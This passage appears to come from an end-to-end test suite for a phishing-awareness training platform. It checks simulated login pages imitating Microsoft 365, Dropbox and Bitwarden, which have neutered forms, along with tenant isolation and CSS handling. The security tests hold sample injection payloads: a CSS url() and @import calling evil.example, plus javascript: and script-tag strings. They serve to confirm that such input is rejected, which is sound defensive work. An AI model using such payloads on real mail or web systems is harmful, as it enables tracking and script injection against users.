  for (const card of seededCards) designs.add(((await api(`/library/templates/${card.id}/preview`, {}, orgA.accessToken)).body.landing.html.match(/class="hx-page (hx-t-[a-z]+)"/) ?? ['', ''])[1]);
  assert(designs.size === 10, `the ten landing pages use ten distinct visual designs (${designs.size})`);
  // --- card thumbnails (same look as the e-mail templates page) ---
  let thumbsOk = 0;
  for (const card of seededCards) {
    const { status: ts, body: th } = await api(`/library/templates/${card.id}/thumbnail`, {}, orgA.accessToken);
    if (ts === 200 && /^<!doctype html>/i.test(th.html) && /<style>[\s\S]*\.hx-page/.test(th.html) && !/<script/i.test(th.html)) thumbsOk += 1;
  }
  assert(thumbsOk === 10, `every library card has a styled, script-free landing-page thumbnail (${thumbsOk}/10)`);
  assert((await api(`/library/templates/${cards[0].id}/thumbnail`)).status === 401, 'thumbnails require authentication');

  assert((await api('/library/templates/00000000-0000-0000-0000-00000000dead/preview', {}, orgA.accessToken)).status === 404, 'unknown template → 404');
  assert((await api('/library/templates/not-a-uuid/preview', {}, orgA.accessToken)).status === 400, 'malformed id → 400');

  // --- the "page-templates" preview and thumbnails must show the page with its CSS ---
  const cardForPreview = cards.find((c) => c.landingPageTemplateId);
  const { body: pageRow } = await api(`/page-templates/${cardForPreview.landingPageTemplateId}`, {}, orgA.accessToken);
  const { body: pagePreview } = await api('/templates/preview', { method: 'POST', body: JSON.stringify({ contentType: 'HTML', body: pageRow.body, templateKind: 'LANDING_PAGE' }) }, orgA.accessToken);
  assert(/^<!doctype html>/i.test(pagePreview.html) && /<style>[\s\S]*\.hx-page/.test(pagePreview.html) && !/<script/i.test(pagePreview.html), 'the page-template preview of a library page carries the Humely stylesheet (no more unstyled preview) and no script');
  const { body: classicPreview } = await api('/templates/preview', { method: 'POST', body: JSON.stringify({ contentType: 'HTML', body: '<h1 style="color:red">Bonjour {{first_name}}</h1>', templateKind: 'LANDING_PAGE' }) }, orgA.accessToken);
  assert(classicPreview.html === '<h1 style="color:red">Bonjour Jean</h1>', 'a classic template preview is returned exactly as before (no stylesheet injected)');

  // --- multi-tenant ---
  const cloud = cards.find((c) => c.slug === 'cloud-session-a-valider');
  assert((await api(`/scenarios/${cloud.id}`, { method: 'PATCH', body: JSON.stringify({ name: 'hacked' }) }, orgA.accessToken)).status >= 400, 'a tenant cannot modify a platform template');
  assert((await api(`/scenarios/${cloud.id}`, { method: 'DELETE' }, orgA.accessToken)).status >= 400, 'a tenant cannot delete a platform template');
  assert((await api(`/page-templates/${cloud.landingPageTemplateId}`, { method: 'PATCH', body: JSON.stringify({ name: 'hacked' }) }, orgA.accessToken)).status >= 400, 'a tenant cannot modify the platform landing page');
  const { status: dupStatus, body: copy } = await api(`/scenarios/${cloud.id}/duplicate`, { method: 'POST' }, orgA.accessToken);
  assert(dupStatus === 201 || dupStatus === 200, 'a tenant can duplicate a platform template into its own editable copy');
  const aList = (await api('/scenarios', {}, orgA.accessToken)).body;
  const bList = (await api('/scenarios', {}, orgB.accessToken)).body;
  assert(aList.some((s) => s.id === copy.id) && !bList.some((s) => s.id === copy.id), "the copy belongs to tenant A only and is invisible to tenant B");
  assert((await api(`/scenarios/${cloud.id}`, {}, orgA.accessToken)).body.name === cloud.name, 'the platform template is unchanged');

  // --- use template → campaign → landing → credential interaction → learning → report ---
  const { body: employee } = await api('/employees', { method: 'POST', body: JSON.stringify({ email: `lib-${stamp}@example.com`, firstName: 'Lib', lastName: 'Test' }) }, orgA.accessToken);
  const { status: cs, body: campaign } = await api('/campaigns', { method: 'POST', body: JSON.stringify({ name: `Library ${stamp}`, objective: 'REDUCE_CLICKS', scenarioId: cloud.id, landingPageTemplateId: cloud.landingPageTemplateId, employeeIds: [employee.id] }) }, orgA.accessToken);
  assert(cs === 201 || cs === 200, 'a campaign can be created from a library template with its landing page');
  const { body: launch } = await api(`/campaigns/${campaign.id}/launch`, { method: 'POST' }, orgA.accessToken);
  const token = launch._devTrackingUrls[0].trackingUrl.split('/t/')[1];
  await waitFor(async () => (await api(`/campaigns/${campaign.id}/report`, {}, orgA.accessToken)).body.kpis.sent >= 1);
  await fetch(`${PUBLIC_URL}/t/${token}`, { redirect: 'manual' });
  const page = await fetch(`${PUBLIC_URL}/p/${token}`);
  const html = await page.text();
  const csp = page.headers.get('content-security-policy') ?? '';
  assert(page.status === 200 && /hx-page/.test(html) && /<style>/.test(html) && /<form[^>]*action="[^"]*\/p\/[^"]+\/submit"/.test(html), 'the served landing page carries its stylesheet and a form wired to the neutered endpoint');
  assert(!/<input[^>]*\sname=/i.test(html) && /form-action/.test(csp) && !/script-src/.test(csp.replace("default-src 'none'", '')), 'no field is named (nothing typed can be transmitted) and the page allows no script');
  const submit = await fetch(`${PUBLIC_URL}/p/${token}/submit`, { method: 'POST', headers: { 'Content-Type': 'application/x-www-form-urlencoded' }, body: `email=x%40y.z&password=${encodeURIComponent(SECRET)}`, redirect: 'manual' });
  assert(submit.status === 303 && !(submit.headers.get('location') ?? '').includes(SECRET), 'submitting redirects to the post-phishing page (303) without echoing the value');
  const { body: rep } = await api(`/campaigns/${campaign.id}/report`, {}, orgA.accessToken);
  assert(rep.funnel.find((f) => f.key === 'submitted').unique === 1, 'the report records the credential interaction (compromised credentials)');

  const { body: view } = await api(`/public/learning/${token}?lang=fr`);
  const m = view.moment;
  assert(m.path === 'CREDENTIAL' && /^PHISHING_CLOUDSESSIONAVALIDER_V1$/.test(m.contentVersion), `the post-phishing page uses the curated content of the template (${m.contentVersion})`);
  assert(m.redFlags.length === cloud.redFlagCount && m.redFlags.some((f) => f.type === 'DOMAIN') && m.redFlags.some((f) => f.type === 'REQUEST'), 'the clues are the template’s own structured red flags');
  assert(m.quiz.length >= 2 && m.quiz.every((q) => Object.keys(q).sort().join() === 'id,kind,options,stem') && m.recommendation, 'curated quiz without answer key, and a recommended behaviour');
  assert(m.scenario.body.flat().some((s) => s.kind === 'mark') && !m.scenario.body.flat().some((s) => /humely-simulation|preheader/.test(s.text) && s.text.includes('Confirmez votre identité')), 'clues are anchored in the replayed message; the hidden preheader is not part of it');
  assert(!JSON.stringify(view).includes(SECRET) && !JSON.stringify(view).includes(`lib-${stamp}@example.com`), 'neither the typed value nor the recipient e-mail appears in the response');
  const enView = (await api(`/public/learning/${token}?lang=en`)).body.moment;
  assert(enView.locale === 'en' && enView.redFlags.length >= 2, 'an English request still works (falls back to derived content, curated text is French)');

  const previewLearning = await api(`/scenarios/${cloud.id}/learning-preview?lang=fr&path=CREDENTIAL&landingPage=1`, {}, orgA.accessToken);
  assert(previewLearning.status === 200 && previewLearning.body.validation.ok === true, 'the admin/learning preview validates the curated content');

  // --- standalone e-mail templates ("E-mails" library): ten, one per landing page, coherent and duplicate-free ---
  const { body: allEmails } = await api('/email-templates', {}, orgA.accessToken);
  const libEmails = allEmails.filter((e) => e.slug && cards.some((c) => `mail-${c.slug}` === e.slug));
  assert(libEmails.length === 10 && new Set(libEmails.map((e) => e.slug)).size === 10, `the e-mail library lists exactly ten platform templates (${libEmails.length})`);
  assert(new Set(allEmails.filter((e) => e.organizationId === null).map((e) => e.name)).size === allEmails.filter((e) => e.organizationId === null).length, 'no duplicated e-mail template name in the platform library');
  assert(libEmails.every((e) => cards.some((c) => `mail-${c.slug}` === e.slug && c.category === e.category)), 'each e-mail template has its landing-page twin (same story, same category)');
  assert(libEmails.every((e) => e.contentType === 'HTML' && !/<script|https?:\/\//i.test(e.body) && [...e.body.matchAll(/href="([^"]*)"/g)].every((m) => m[1] === '{{link}}')), 'e-mail templates contain only the tracking placeholder as link and no script');
  const { body: mailPreview } = await api('/templates/preview', { method: 'POST', body: JSON.stringify({ contentType: 'HTML', body: libEmails[0].body, subject: libEmails[0].subject, templateKind: 'EMAIL' }) }, orgA.accessToken);
  assert(/Bonjour Jean,/.test(mailPreview.html) && /<table/.test(mailPreview.html) && !/<script/i.test(mailPreview.html), 'the e-mail preview renders the template with sample variables');
  assert((await api(`/email-templates/${libEmails[0].id}`, { method: 'PATCH', body: JSON.stringify({ name: 'hacked' }) }, orgA.accessToken)).status >= 400, 'a tenant cannot modify a platform e-mail template');
  assert((await api(`/email-templates/${libEmails[0].id}`, { method: 'DELETE' }, orgA.accessToken)).status >= 400, 'a tenant cannot delete a platform e-mail template');
  // --- contract of the campaign detail page: it lists recipients from /report/recipients and reads campaign.metrics ---
  const { body: detail } = await api(`/campaigns/${campaign.id}`, {}, orgA.accessToken);
  assert(['sent', 'delivered', 'opened', 'clicked', 'submitted', 'reported'].every((k) => typeof detail.metrics?.[k] === 'number'), 'the campaign detail exposes every metric the detail page displays');
  const { body: detailReport } = await api(`/campaigns/${campaign.id}/report`, {}, orgA.accessToken);
  const { body: detailRecipients } = await api(`/campaigns/${campaign.id}/report/recipients?pageSize=100`, {}, orgA.accessToken);
  assert(!('recipients' in detailReport) && Array.isArray(detailRecipients.items) && detailRecipients.items.every((r) => r.recipientId && typeof r.name === 'string' && typeof r.email === 'string' && typeof r.status === 'string' && typeof r.submitted === 'boolean'), 'recipients come from /report/recipients (items with recipientId, name, email, status, submitted) — the report itself has no recipient list');

  // --- the standalone Microsoft 365 pair (page + e-mail): visible, ACTIVE, styled, single copy ---
  const { body: allPages } = await api('/page-templates', {}, orgA.accessToken);
  const msftPages = allPages.filter((p) => p.name === 'Connexion Microsoft 365');
  assert(msftPages.length === 1 && msftPages[0].slug === 'microsoft-365-signin' && msftPages[0].isActive === true, 'the Microsoft 365 page exists once, is active and listed (the library clean-up never hides standalone pages)');
  const { body: msftPreview } = await api('/templates/preview', { method: 'POST', body: JSON.stringify({ contentType: 'HTML', body: msftPages[0].body, templateKind: 'LANDING_PAGE' }) }, orgA.accessToken);
  assert(/class="hx-page hx-t-msft"/.test(msftPreview.html) && /#f25022/.test(msftPreview.html) && /type="password"/.test(msftPreview.html) && !/<input[^>]*\sname=/i.test(msftPreview.html) && !/<script/i.test(msftPreview.html), 'its preview carries the Microsoft-style stylesheet, a password field, no named field and no script');
  const msftMail = allEmails.filter((e) => e.slug === 'mail-microsoft-365');
  assert(msftMail.length === 1 && msftMail[0].subject === 'Action requise : votre mot de passe expire aujourd’hui' && [...msftMail[0].body.matchAll(/href="([^"]*)"/g)].every((m) => m[1] === '{{link}}'), 'the matching Microsoft 365 e-mail exists once and only links to the tracking placeholder');

  const twin = cards.find((c) => `mail-${c.slug}` === libEmails[0].slug);
  const { status: ecs, body: emailCampaign } = await api('/campaigns', { method: 'POST', body: JSON.stringify({ name: `Mail ${stamp}`, objective: 'REDUCE_CLICKS', emailTemplateId: libEmails[0].id, landingPageTemplateId: twin.landingPageTemplateId, employeeIds: [employee.id] }) }, orgA.accessToken);
  assert(ecs === 201 || ecs === 200, 'a campaign can combine a library e-mail template with its landing page');
  const { status: els } = await api(`/campaigns/${emailCampaign.id}/launch`, { method: 'POST' }, orgA.accessToken);
  assert(els === 200 || els === 201, 'that campaign launches');

  // --- HRM compatibility ---
  assert(cloud.riskSignals.includes('CREDENTIAL_INTERACTION') && cloud.riskSignals.includes('REPORTED'), 'the template declares Human Risk Engine signals');
}

async function testImportedTemplates(orgA, orgB) {
  console.log('\nImported templates (library/imported/): visible in every org, images self-hosted, forms neutered end to end');
  const stamp = Date.now();

  const pages = (await api('/page-templates', {}, orgA.accessToken)).body;
  const bitwarden = pages.find((p) => p.name === 'Bitwarden — Connexion au coffre-fort');
  const swile = pages.find((p) => p.name === 'Swile — Connexion');
  const dropboxLogin = pages.find((p) => p.name === 'Dropbox — Connexion');
  assert(bitwarden && swile && dropboxLogin, 'the imported landing pages are visible in the tenant template list, like any other system template');
  assert(bitwarden.category === 'Bitwarden' && swile.category === 'Swile' && dropboxLogin.category === 'Dropbox', 'each is categorized by vendor');
  const emails = (await api('/email-templates', {}, orgA.accessToken)).body;
  const dropboxMail = emails.find((e) => e.name.startsWith('Dropbox —'));
  assert(dropboxMail && dropboxMail.category === 'Dropbox', 'the imported e-mail is visible and categorized too');

  // Same catalogue for every organisation (organization_id IS NULL, exactly like the curated library).
  const pagesB = (await api('/page-templates', {}, orgB.accessToken)).body;
  assert(pagesB.some((p) => p.id === bitwarden.id) && pagesB.some((p) => p.id === dropboxLogin.id), 'organisation B sees the same imported pages (system templates, not tenant data)');

  const allImportedBodies = bitwarden.body + swile.body + dropboxLogin.body + dropboxMail.body;
  // No third-party host is ever referenced: every asset a template needs is served by Humely itself.
  assert(!/usecure\.io|caniphish\.com|cloudfront\.net|itsecuredesk\.com/.test(allImportedBodies), 'no vendor CDN/domain remains in the stored HTML');
  // The vendor's own class/id naming convention (u-row, u_body, u_content_form_N, …) was renamed to Humely's own
  // (hml-row, hml_body, …) — same layout, no fingerprint of the source tool it was imported from.
  assert(!/\bu[-_](row|col|body|content)[a-zA-Z0-9_-]*/.test(allImportedBodies), 'no usecure/caniphish-style CSS class or id naming remains');
  assert(/hml-row|hml_body|hml_content_form/.test(bitwarden.body), 'the renamed classes are the ones actually used (rename applied, not just deleted)');
  assert(bitwarden.body.includes('/imported-templates/assets/'), 'its image points at Humely-hosted storage');
  const imgUrl = bitwarden.body.match(/src="(\/imported-templates\/assets\/[^"]+)"/)[1];
  const imgResponse = await fetch(`${PUBLIC_URL}${imgUrl}`);
  assert(imgResponse.status === 200 && /image\//.test(imgResponse.headers.get('content-type') ?? ''), `the re-hosted image is actually served (got ${imgResponse.status})`);

  // Dropbox — Connexion: two re-hosted images (wordmark + Google/Apple buttons screenshot), and its
  // <style> block's own ID selectors (#hml_body, #hml_content_form_4…) actually match — this is the
  // exact class of bug reported for "Bitward" (id stripped even though the <style> block survived).
  assert(dropboxLogin.body.includes('/imported-templates/assets/dropbox-wordmark.png') && dropboxLogin.body.includes('/imported-templates/assets/dropbox-oauth-buttons.png'), 'both Dropbox login page images point at Humely-hosted storage');
  for (const path of ['/imported-templates/assets/dropbox-wordmark.png', '/imported-templates/assets/dropbox-oauth-buttons.png']) {
    const r = await fetch(`${PUBLIC_URL}${path}`);
    assert(r.status === 200 && /image\//.test(r.headers.get('content-type') ?? ''), `${path} is actually served (got ${r.status})`);
  }
  assert(/id="hml_body"/.test(dropboxLogin.body) && /#hml_body a/.test(dropboxLogin.body), 'the Dropbox login page keeps both the id attribute AND the ID-selector rule targeting it');
  assert(/id="hml_content_form_4"/.test(dropboxLogin.body) && /#hml_content_form_4 button:hover/.test(dropboxLogin.body), 'its form-specific ID-selector rules (incl. a :hover state) are likewise preserved, not silently dead');
  assert(!/name="usecure_password"/.test(dropboxLogin.body) && dropboxLogin.body.includes('name="password"'), "the vendor's own usecure_password field name was normalized to password, like every other imported template");

  // No vendor placeholder syntax survives the import (usecure's %...% or caniphish's {{.Field}}) — only Humely's own.
  assert(!/%[a-z_]+%|\{\{\.[A-Za-z-]+\}\}/.test(allImportedBodies), 'vendor placeholder syntax was rewritten to {{first_name}}/{{link}}/…');

  // --- end to end: launch a real campaign with an imported page + e-mail, fetch the page exactly as an employee would ---
  const employee = (await api('/employees', { method: 'POST', body: JSON.stringify({ email: `import-check-${stamp}@example.com`, firstName: 'Imp', lastName: 'Ortee' }) }, orgA.accessToken)).body;
  const campaign = (await api('/campaigns', { method: 'POST', body: JSON.stringify({ name: `Import check ${stamp}`, objective: 'REDUCE_CLICKS', emailTemplateId: dropboxMail.id, landingPageTemplateId: bitwarden.id, employeeIds: [employee.id] }) }, orgA.accessToken)).body;
  const launch = (await api(`/campaigns/${campaign.id}/launch`, { method: 'POST' }, orgA.accessToken)).body;
  const trackingUrl = launch._devTrackingUrls[0].trackingUrl;
  const token = trackingUrl.split('/').pop();

  const click = await fetch(`${PUBLIC_URL}/t/${token}`, { redirect: 'manual' });
  assert(click.status === 302, `clicking the tracking link redirects to the landing page (got ${click.status})`);
  const pageUrl = click.headers.get('location');
  const served = await (await fetch(pageUrl)).text();

  assert((served.match(/<html/gi) ?? []).length === 1, 'the served page is ONE document — not nested inside a second <html> wrapper');
  assert(served.includes('/imported-templates/assets/bitwarden-hero.png'), 'the served page still loads the Humely-hosted image');
  assert(!/<form[^>]*action="[^"]*usecure|%phishing_link%/i.test(served), "the vendor's own form action/placeholder never reaches the served page");
  assert(/action="[^"]*\/p\/[^"]+\/submit"/.test(served), "the form's action was rewritten to Humely's own neutered submit endpoint");
  assert(!/name="(email|password)"/.test(served), 'field names were stripped at serve time — nothing typed can ever be posted back, named or not');
  assert(/<style/i.test(served) && /\.hml-row/.test(served), 'the served page still carries its own <style> block with the (renamed) design CSS — the design actually applies');

  // --- same end-to-end proof, specifically for the Dropbox login page (id-selector-heavy CSS) ---
  const employee2 = (await api('/employees', { method: 'POST', body: JSON.stringify({ email: `import-check-dbx-${stamp}@example.com`, firstName: 'Imp', lastName: 'Ortee' }) }, orgA.accessToken)).body;
  const campaign2 = (await api('/campaigns', { method: 'POST', body: JSON.stringify({ name: `Import check dropbox ${stamp}`, objective: 'REDUCE_CLICKS', emailTemplateId: dropboxMail.id, landingPageTemplateId: dropboxLogin.id, employeeIds: [employee2.id] }) }, orgA.accessToken)).body;
  const launch2 = (await api(`/campaigns/${campaign2.id}/launch`, { method: 'POST' }, orgA.accessToken)).body;
  const token2 = launch2._devTrackingUrls[0].trackingUrl.split('/').pop();
  const click2 = await fetch(`${PUBLIC_URL}/t/${token2}`, { redirect: 'manual' });
  const served2 = await (await fetch(click2.headers.get('location'))).text();
  assert((served2.match(/<html/gi) ?? []).length === 1, 'the served Dropbox login page is ONE document too');
  assert(served2.includes('/imported-templates/assets/dropbox-wordmark.png') && served2.includes('/imported-templates/assets/dropbox-oauth-buttons.png'), 'both its images are served at serve time');
  assert(/<style/i.test(served2) && /#hml_body a/.test(served2), 'its <style> block, including the #hml_body ID selector, reaches the served page');
  assert(/id="hml_body"/.test(served2), 'and the id attribute the selector targets is still on the element at serve time');
  assert(!/name="(email|password)"/.test(served2), 'field names are stripped at serve time here too — nothing typed can ever be posted back');
  assert(/action="[^"]*\/p\/[^"]+\/submit"/.test(served2), "its form action was rewritten to Humely's own neutered submit endpoint");
  assert((await api(`/campaigns/${campaign2.id}`, { method: 'DELETE' }, orgA.accessToken)).status === 200, 'the Dropbox-login verification campaign cleans up after itself');

  // --- the "Aperçu" endpoints (list/thumbnail/campaign-picker) render the SAME CSS, not the strict draft sanitizer ---
  const pagePreview = (await api(`/page-templates/${bitwarden.id}/preview`, {}, orgA.accessToken)).body;
  assert(/<style/i.test(pagePreview.html) && /\.hml-row/.test(pagePreview.html), 'the page-template preview endpoint keeps the <style> block (this is the bug that was reported: "le CSS ne s’applique pas")');
  // The e-mail preview now goes through compileEmailHtml (CSS inlining — see template-compiler/):
  // its base .hml-row rules are inlined onto elements, and only the media-query-scoped .hml-row
  // rules (which can't be inlined onto a specific element) remain in a retained <style> block.
  const emailPreview = (await api(`/email-templates/${dropboxMail.id}/preview`, {}, orgA.accessToken)).body;
  assert(/<style/i.test(emailPreview.html) && /\.hml-row/.test(emailPreview.html), 'the e-mail preview keeps a retained <style> block for the rules CSS inlining cannot resolve (media queries)');
  assert(!/<style>[^<]*\.hml_body/.test(emailPreview.html), 'a rule that CAN be resolved to a specific element (like .hml_body) is inlined, not left in the <style> block');
  const draftPreview = (await api('/templates/preview', { method: 'POST', body: JSON.stringify({ contentType: 'HTML', body: bitwarden.body, templateKind: 'LANDING_PAGE' }) }, orgA.accessToken)).body;
  assert(/<style/i.test(draftPreview.html), 'the DRAFT preview endpoint (unsaved tenant content) now keeps a pasted <style> block for a LANDING_PAGE — this is the actual fix for "le CSS ne s’applique pas"');

  assert((await api(`/campaigns/${campaign.id}`, { method: 'DELETE' }, orgA.accessToken)).status === 200, 'the verification campaign cleans up after itself');
}

async function testEmailCssCompilationAndTemplateImmutability(orgA) {
  console.log('\nTemplate Studio engine: <style> support, CSS inlining for e-mail, security, and immutable campaign snapshots');
  const stamp = Date.now();

  // --- the exact bug report: a pasted <style> block used to be silently stripped on save ---
  const styledEmailBody = '<style>.hero{background:#111827;color:#ffffff;padding:40px}.button{background:#2563eb;color:#ffffff;padding:14px 24px;border-radius:8px}</style><div class="hero"><h1>Bonjour {{first_name}}</h1><a class="button" href="{{link}}">Consulter le document</a></div>';
  const email = (await api('/email-templates', { method: 'POST', body: JSON.stringify({ name: `CSS check ${stamp}`, subject: 'Sujet', category: 'Général', contentType: 'HTML', body: styledEmailBody }) }, orgA.accessToken)).body;
  assert(email.body.includes('<style>'), 'a pasted <style> block now survives sanitization on save (used to be silently stripped)');

  // --- the actual fix: the stored <style> block is compiled — CSS inlined — for an e-mail ---
  const emailPreview = (await api(`/email-templates/${email.id}/preview`, {}, orgA.accessToken)).body;
  assert(!/<style/i.test(emailPreview.html), 'the e-mail preview has no leftover <style> tag: every rule here was inlinable, so all of it was inlined');
  assert(/class="hero" style="[^"]*background:\s*#111827/.test(emailPreview.html), 'the .hero rule was inlined onto the element as a style attribute');
  assert(/class="button"[^>]*style="[^"]*background:\s*#2563eb/.test(emailPreview.html) && /border-radius:\s*8px/.test(emailPreview.html), 'the .button rule (including border-radius) was inlined too');
  assert(emailPreview.html.includes('Bonjour Jean'), 'sample variables are still substituted after compilation');

  // --- landing pages: the <style> block is kept AS-IS, never inlined (rendered in a real browser) ---
  const styledLandingBody = '<style>.card{background:#f3f4f6;padding:24px}.title{color:#111827}</style><div class="card"><p class="title">Bonjour {{first_name}}</p></div>';
  const landing = (await api('/page-templates', { method: 'POST', body: JSON.stringify({ name: `CSS check ${stamp}`, description: '', category: 'Général', contentType: 'HTML', body: styledLandingBody }) }, orgA.accessToken)).body;
  const landingPreview = (await api(`/page-templates/${landing.id}/preview`, {}, orgA.accessToken)).body;
  assert(/<style>[^<]*\.card/.test(landingPreview.html), 'a landing page keeps its <style> block verbatim — no CSS inlining, the two compilers are genuinely different');
  assert(!/class="card" style="[^"]*background/.test(landingPreview.html), 'and (unlike e-mail) its rules are NOT inlined onto the element');

  // --- real-world exported HTML (usecure/Unlayer-style builders) is ID-selector-heavy: `id` must
  // survive sanitization too, or a perfectly safe <style> block would render with half its rules
  // silently matching nothing (id="…" stripped while style stays intact — looks "broken" all the same) ---
  const idSelectorBody = '<style>#hero a{color:#2563eb}#hero .btn:hover{background:#1d4ed8}</style><div id="hero"><a class="btn" href="{{link}}">Go</a></div>';
  const idEmail = (await api('/email-templates', { method: 'POST', body: JSON.stringify({ name: `ID selectors ${stamp}`, subject: 'Sujet', category: 'Général', contentType: 'HTML', body: idSelectorBody }) }, orgA.accessToken)).body;
  assert(idEmail.body.includes('id="hero"'), 'an id attribute referenced by the <style> block survives sanitization (only style/class were kept before this fix)');
  const idEmailPreview = (await api(`/email-templates/${idEmail.id}/preview`, {}, orgA.accessToken)).body;
  assert(/id="hero"[^>]*>[\s\S]*?<a[^>]*style="[^"]*color:\s*#2563eb/.test(idEmailPreview.html), 'the #hero a rule (an ID selector) was actually inlined — it would silently match nothing if id had been stripped');
  const idLanding = (await api('/page-templates', { method: 'POST', body: JSON.stringify({ name: `ID selectors ${stamp}`, description: '', category: 'Général', contentType: 'HTML', body: idSelectorBody }) }, orgA.accessToken)).body;
  const idLandingPreview = (await api(`/page-templates/${idLanding.id}/preview`, {}, orgA.accessToken)).body;
  assert(/id="hero"/.test(idLandingPreview.html) && /#hero \.btn:hover/.test(idLandingPreview.html), 'a landing page keeps both the id attribute and the ID-selector rule (including :hover) that targets it');

  // --- the draft preview endpoint (unsaved content) goes through the same compiler, selected by templateKind ---
  const draftEmailPreview = (await api('/templates/preview', { method: 'POST', body: JSON.stringify({ contentType: 'HTML', body: styledEmailBody, templateKind: 'EMAIL' }) }, orgA.accessToken)).body;
  assert(!/<style/i.test(draftEmailPreview.html), 'an EMAIL draft preview is inlined too, before the template is even saved — preview matches what publishing would produce');
  const draftLandingPreview = (await api('/templates/preview', { method: 'POST', body: JSON.stringify({ contentType: 'HTML', body: styledLandingBody, templateKind: 'LANDING_PAGE' }) }, orgA.accessToken)).body;
  assert(/<style>[^<]*\.card/.test(draftLandingPreview.html), 'a LANDING_PAGE draft preview keeps its <style> block');
  const missingKind = await api('/templates/preview', { method: 'POST', body: JSON.stringify({ contentType: 'HTML', body: styledEmailBody }) }, orgA.accessToken);
  assert(missingKind.status === 400, 'templateKind is a required field on the preview endpoint — a malformed request is rejected, never silently guessed');

  // --- security: a <style> block cannot smuggle a network-capable or executable CSS construct ---
  const maliciousPayloads = ['url(https://evil.example/track.png)', '@import url(https://evil.example/x.css)', 'javascript:alert(1)', 'expression(alert(1))'];
  for (const payload of maliciousPayloads) {
    const res = await api('/email-templates', { method: 'POST', body: JSON.stringify({ name: `Malicious ${stamp}`, subject: 'x', category: 'Général', contentType: 'HTML', body: `<style>.x{background:${payload}}</style><div class="x">x</div>` }) }, orgA.accessToken);
    assert(res.status === 400, `a <style> block containing "${payload}" is rejected (400) on save, not silently stripped or stored`);
  }
  const maliciousLanding = await api('/page-templates', { method: 'POST', body: JSON.stringify({ name: `Malicious ${stamp}`, description: '', category: 'Général', contentType: 'HTML', body: '<style>.x{background:url(https://evil.example/track.png)}</style>' }) }, orgA.accessToken);
  assert(maliciousLanding.status === 400, 'the same <style> block validation applies to landing pages, not just e-mail');
  const maliciousDraft = await api('/templates/preview', { method: 'POST', body: JSON.stringify({ contentType: 'HTML', body: '<style>.x{background:url(https://evil.example/track.png)}</style>', templateKind: 'EMAIL' }) }, orgA.accessToken);
  assert(maliciousDraft.status === 400, 'and to the unsaved draft preview endpoint too — the check runs before anything is compiled or shown');

  // --- immutability: a campaign freezes the template content it was created with ---
  const original = 'ORIGINAL-CONTENT-MARKER';
  const edited = 'EDITED-CONTENT-MARKER';
  const immutableEmail = (await api('/email-templates', { method: 'POST', body: JSON.stringify({ name: `Immutable ${stamp}`, subject: 'Sujet', category: 'Général', contentType: 'HTML', body: `<p>${original} {{link}}</p>` }) }, orgA.accessToken)).body;
  const immutableLanding = (await api('/page-templates', { method: 'POST', body: JSON.stringify({ name: `Immutable ${stamp}`, description: '', category: 'Général', contentType: 'HTML', body: `<p>${original}</p>` }) }, orgA.accessToken)).body;
  const employee = (await api('/employees', { method: 'POST', body: JSON.stringify({ email: `css-immut-${stamp}@example.com`, firstName: 'Im', lastName: 'Mut' }) }, orgA.accessToken)).body;
  const campaign = (await api('/campaigns', { method: 'POST', body: JSON.stringify({ name: `Immutable ${stamp}`, objective: 'REDUCE_CLICKS', emailTemplateId: immutableEmail.id, landingPageTemplateId: immutableLanding.id, employeeIds: [employee.id] }) }, orgA.accessToken)).body;

  const afterCreate = (await api(`/campaigns/${campaign.id}`, {}, orgA.accessToken)).body;
  assert(afterCreate.emailTemplateSnapshot?.body?.includes(original), 'the e-mail template content was snapshotted onto the campaign at creation time');
  assert(afterCreate.landingPageTemplateSnapshot?.body?.includes(original), 'the landing template content was snapshotted too');

  // Edit BOTH source templates now that the campaign already exists.
  await api(`/email-templates/${immutableEmail.id}`, { method: 'PATCH', body: JSON.stringify({ name: immutableEmail.name, subject: immutableEmail.subject, category: immutableEmail.category, contentType: 'HTML', body: `<p>${edited} {{link}}</p>` }) }, orgA.accessToken);
  await api(`/page-templates/${immutableLanding.id}`, { method: 'PATCH', body: JSON.stringify({ name: immutableLanding.name, description: '', category: immutableLanding.category, contentType: 'HTML', body: `<p>${edited}</p>` }) }, orgA.accessToken);

  const afterEdit = (await api(`/campaigns/${campaign.id}`, {}, orgA.accessToken)).body;
  assert(afterEdit.emailTemplateSnapshot.body.includes(original) && !afterEdit.emailTemplateSnapshot.body.includes(edited), "the campaign's e-mail snapshot is untouched by editing the source template afterwards");
  assert(afterEdit.landingPageTemplateSnapshot.body.includes(original) && !afterEdit.landingPageTemplateSnapshot.body.includes(edited), "the campaign's landing snapshot is untouched too");

  const editedEmailNow = (await api(`/email-templates/${immutableEmail.id}`, {}, orgA.accessToken)).body;
  assert(editedEmailNow.body.includes(edited), 'meanwhile the source template itself DID change — only the already-created campaign is frozen, not the template library');

  // Launch the campaign and confirm what is actually served is the frozen snapshot, not the edit.
  const launch = (await api(`/campaigns/${campaign.id}/launch`, { method: 'POST' }, orgA.accessToken)).body;
  const trackingUrl = launch._devTrackingUrls[0].trackingUrl;
  const token = trackingUrl.split('/').pop();
  const click = await fetch(`${PUBLIC_URL}/t/${token}`, { redirect: 'manual' });
  const pageUrl = click.headers.get('location');
  const served = await (await fetch(pageUrl)).text();
  assert(served.includes(original) && !served.includes(edited), 'the actually served landing page shows the ORIGINAL (snapshotted) content, not the edit made after the campaign was created');

  assert((await deleteCampaignWhenSent(campaign.id, orgA.accessToken)).status === 200, 'cleanup');
}

async function testVisualBlockEditor(orgA, orgB) {
  console.log('\nTemplate Studio — visual block editor: server-side compilation, round-trip, security, campaign send');
  const stamp = Date.now();

  const heading = { id: 'h1', type: 'HEADING', props: { text: 'Bonjour {{first_name}}', level: 2, align: 'center', color: '#111827', fontSize: 24 } };
  const button = { id: 'b1', type: 'BUTTON', props: { text: 'Consulter', href: '{{link}}', align: 'center', backgroundColor: '#2563eb', textColor: '#ffffff', borderRadius: 8 } };
  const columns = { id: 'c1', type: 'COLUMNS', props: { columns: [[{ id: 'l1', type: 'TEXT', props: { text: 'Colonne 1', align: 'left', color: '#374151', fontSize: 14 } }], [{ id: 'l2', type: 'TEXT', props: { text: 'Colonne 2', align: 'left', color: '#374151', fontSize: 14 } }]], gap: 16 } };

  // --- create: the server computes `body`, it is never taken from the client ---
  const smuggledBody = '<script>alert(1)</script>this-should-never-be-stored';
